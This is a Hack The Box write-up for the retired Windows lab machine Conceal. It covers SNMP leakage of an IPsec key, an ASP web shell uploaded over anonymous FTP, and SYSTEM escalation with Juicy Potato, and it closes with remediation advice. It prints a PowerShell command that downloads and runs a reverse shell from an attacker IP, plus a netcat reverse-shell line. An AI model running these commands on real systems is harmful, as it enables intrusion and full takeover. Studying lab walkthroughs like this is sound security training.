# Hack The Box — Conceal

**Platform:** Hack The Box
**Difficulty:** Hard
**OS:** Windows 10 Enterprise
**Target IP:** 10.10.10.116
**Skills:** SNMP community-string enumeration, IKE/IPsec (ISAKMP) VPN reconnaissance and connection setup, anonymous-FTP-to-web file-upload RCE, `SeImpersonatePrivilege` abuse via Juicy Potato
**Status:** Retired — safe to publish per HTB policy
**Redaction note:** Flag contents are replaced with `[REDACTED]` below; the method used to obtain them is left fully intact and reproducible.

## Summary
Conceal is almost entirely gated behind network-layer access rather than application vulnerabilities: a default SNMP community string leaks the pre-shared key for an IPsec VPN, and only after that VPN tunnel is actually established does the box's real TCP attack surface (FTP, web, SMB) become reachable at all. Once inside, an anonymous FTP share that's also served over HTTP gives a straightforward file-upload path to a web shell, and a classic `SeImpersonatePrivilege` misconfiguration takes that to SYSTEM via Juicy Potato.

## Enumeration

### Nmap
A default TCP scan returns **nothing** — every port appears filtered, which is itself the box's defining characteristic (and the reason for its name): nothing is reachable until a secure tunnel is negotiated first. A UDP scan is what actually finds the entry points:

| Port | Service |
|------|---------|
| 161/udp | SNMP |
| 500/udp | ISAKMP |

**ISAKMP** (Internet Security Association and Key Management Protocol, commonly just called IKE — Internet Key Exchange) is the protocol used to negotiate and establish the security associations and cryptographic keys an IPsec VPN needs before it can pass any traffic. Its presence here, with everything else closed, is the clearest possible signal that the box's real services sit behind an IPsec tunnel and won't appear in a scan until that tunnel exists.

### SNMP enumeration
```bash
snmpwalk -c public -v 1 conceal.htb
```
The community string `public` is SNMP's well-known, frequently-left-enabled default read-only credential, and it works here — a misconfiguration on its own, since SNMP is meant to expose device management data, not application secrets. Among the returned OIDs is what turns out to be the **IPsec pre-shared key**, stored (almost certainly as a config-management convenience by whoever set the box up) in an SNMP field such as the system contact/description: an MD5-style hash, `9C8B1A372B1878851BE2C097031B6E43`, which cracks (offline, or via an online rainbow-table lookup like CrackStation) to `Dudecake1!`.

### IKE enumeration
```bash
ike-scan -M 10.10.10.116
```
This fingerprints the IKE daemon's supported transform set rather than just confirming the port is open — it reports the specific algorithms the server will negotiate with: `Enc=3DES`, `Hash=SHA1`, `Group=2:modp1024`, `Auth=PSK`. Knowing these in advance means a client config can be built that will actually be accepted on the first attempt, instead of trial-and-erroring through IKE's many possible cipher/DH-group combinations.

## Initial Access

**Technique 1: Establishing an IPsec VPN tunnel using a leaked PSK to unlock the real attack surface**

With the PSK and the negotiated algorithm set in hand, a StrongSwan IPsec configuration is built to connect as a legitimate VPN peer:

```
# /etc/ipsec.conf
conn lord-to-conceal
    authby=secret
    auto=route
    keyexchange=ikev1
    ike=3des-sha1-modp1024
    left=10.10.xx.xx
    right=10.10.10.116
    type=transport
    esp=3des-sha1
    rightprotoport=tcp
```
```
# /etc/ipsec.secrets
include /var/lib/strongswan/ipsec.secrets.inc
10.10.14.54 10.10.10.116 : PSK "Dudecake1!"
```
```bash
ipsec start
ipsec up lord-to-conceal
```
Using `type=transport` rather than tunnel mode matters here: transport mode encrypts/authenticates the payload of IP packets between the two specific hosts without wrapping them in an additional outer IP header the way tunnel mode would — appropriate since this is meant to behave like a direct, secured host-to-host link rather than routing an entire subnet through the VPN.

Once the tunnel is up, a fresh TCP scan against the same IP suddenly returns a completely different picture — the "firewall" blocking everything earlier wasn't a firewall in the traditional sense, it was simply that nothing was listening on the untrusted interface at all:

| Port | Service |
|------|---------|
| 21 | FTP |
| 80 | Microsoft IIS httpd 10.0 |
| 135 | msrpc |
| 139 | netbios-ssn |
| 445 | SMB |

**Technique 2: Anonymous FTP upload to a web-served directory → ASP web shell**

FTP permits anonymous login with no files present, but the directory itself turns out to matter more than its contents: directory brute-forcing the web server finds an `/upload` path, and a test file dropped via anonymous FTP shows up there when browsed over HTTP — confirming the FTP root and a web-accessible directory are the same filesystem location. IIS evidently has this folder configured to serve uploaded content directly, with no restriction tying the FTP write access to a lower execution privilege.

An `.aspx` reverse shell uploaded the same way fails to execute (IIS 10 here apparently isn't configured to run `.aspx` from this particular directory, or ASP.NET handler mapping doesn't apply to it) — so the payload is switched to classic **ASP** instead, which IIS does execute:
```
ftp> put shell.asp
```
```
http://10.10.10.116/upload/shell.asp
```
To go from one-shot command execution to an interactive session, a Nishang `Invoke-PowerShellTcp.ps1` payload is hosted and pulled down via the shell's command-execution parameter:
```bash
nc -lvnp 9001
```
```
http://10.10.10.116/upload/shell.asp?cmd=powershell%20iex(New-Object%20Net.Webclient).downloadstring(%27http://10.10.14.15/rev.ps1%27)
```
This lands a shell as the local service/web account (`destitute`).

User flag: `proof.txt` → `[REDACTED]`

## Privilege Escalation

**Technique: `SeImpersonatePrivilege` abuse via Juicy Potato**

```powershell
whoami /priv
```
confirms the current account holds `SeImpersonatePrivilege` — the same privilege class abused by the entire "Potato" family of exploits (Rotten/Juicy/Lonely/Rogue Potato). **Juicy Potato** works by abusing Windows COM's handling of a specific set of CLSIDs: it starts a local, fake OOP (out-of-process) COM server and then asks the real Windows COM service infrastructure to instantiate an object using a CLSID that it knows runs as `NT AUTHORITY\SYSTEM` (commonly via `wuauserv`, the Windows Update service, or similar long-running system services). Because of how Windows negotiates authentication for these COM activation requests over the loopback interface, SYSTEM ends up authenticating to the attacker's fake listener — and since `SeImpersonatePrivilege` is held, that captured SYSTEM token can be impersonated to launch an arbitrary process with full SYSTEM rights.

Juicy Potato's CLSID list is OS-version-specific, since which COM classes are registered — and which of those happen to be launchable this way — differs across Windows builds. `systeminfo` identifies the host as **Windows 10 Enterprise**, and cross-referencing that against the maintained CLSID list for this OS version gives the `wuauserv` CLSID:
```
{e60687f7-01a1-40aa-86ac-db1cbf673334}
```

```powershell
invoke-webrequest -uri http://10.10.14.54:1234/juicypotato.exe -outfile jp.exe
```
A `.bat` file is staged to launch a reverse shell (`nc.exe -e cmd.exe 10.10.14.54 1337`), and Juicy Potato is pointed at that batch file as the process to launch once it obtains the SYSTEM token:
```bash
nc -lnvp 1337
```
```
jp.exe -t * -p rev.bat -l 1337 -c {e60687f7-01a1-40aa-86ac-db1cbf673334}
```
This returns a shell running as `NT AUTHORITY\SYSTEM`.

Root flag: `proof.txt` → `[REDACTED]`

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Default SNMP community string | `public` (read-only, well-known default) was left enabled and exposed sensitive configuration data | Disable SNMP v1/v2c or change the community string from its default; prefer SNMPv3 with proper authentication/encryption |
| Secret material stored in SNMP-readable fields | IPsec PSK was placed somewhere SNMP could read it back out | Never store credentials/keys in device management metadata fields (contact, description, etc.) |
| FTP write directory served directly by the web server | Anonymous FTP upload directory doubled as a web-executable path with no separation of privilege | Never allow write access (FTP, SMB, etc.) to a directory the web server will also execute scripts from; isolate upload directories and disable script execution on them |
| `SeImpersonatePrivilege` granted to a service-level account | Allowed trivial SYSTEM escalation via the Potato exploit family | Avoid granting this privilege unless strictly necessary; keep Windows patched against known COM-activation abuse vectors and monitor for anomalous local RPC/COM activity |

## Tools Used
- Nmap (TCP + UDP)
- snmpwalk / snmp-check
- CrackStation (hash lookup)
- ike-scan
- StrongSwan (`ipsec` IKEv1 client)
- FTP client
- Gobuster/dirb (directory brute-forcing)
- Nishang (`Invoke-PowerShellTcp.ps1`)
- Juicy Potato
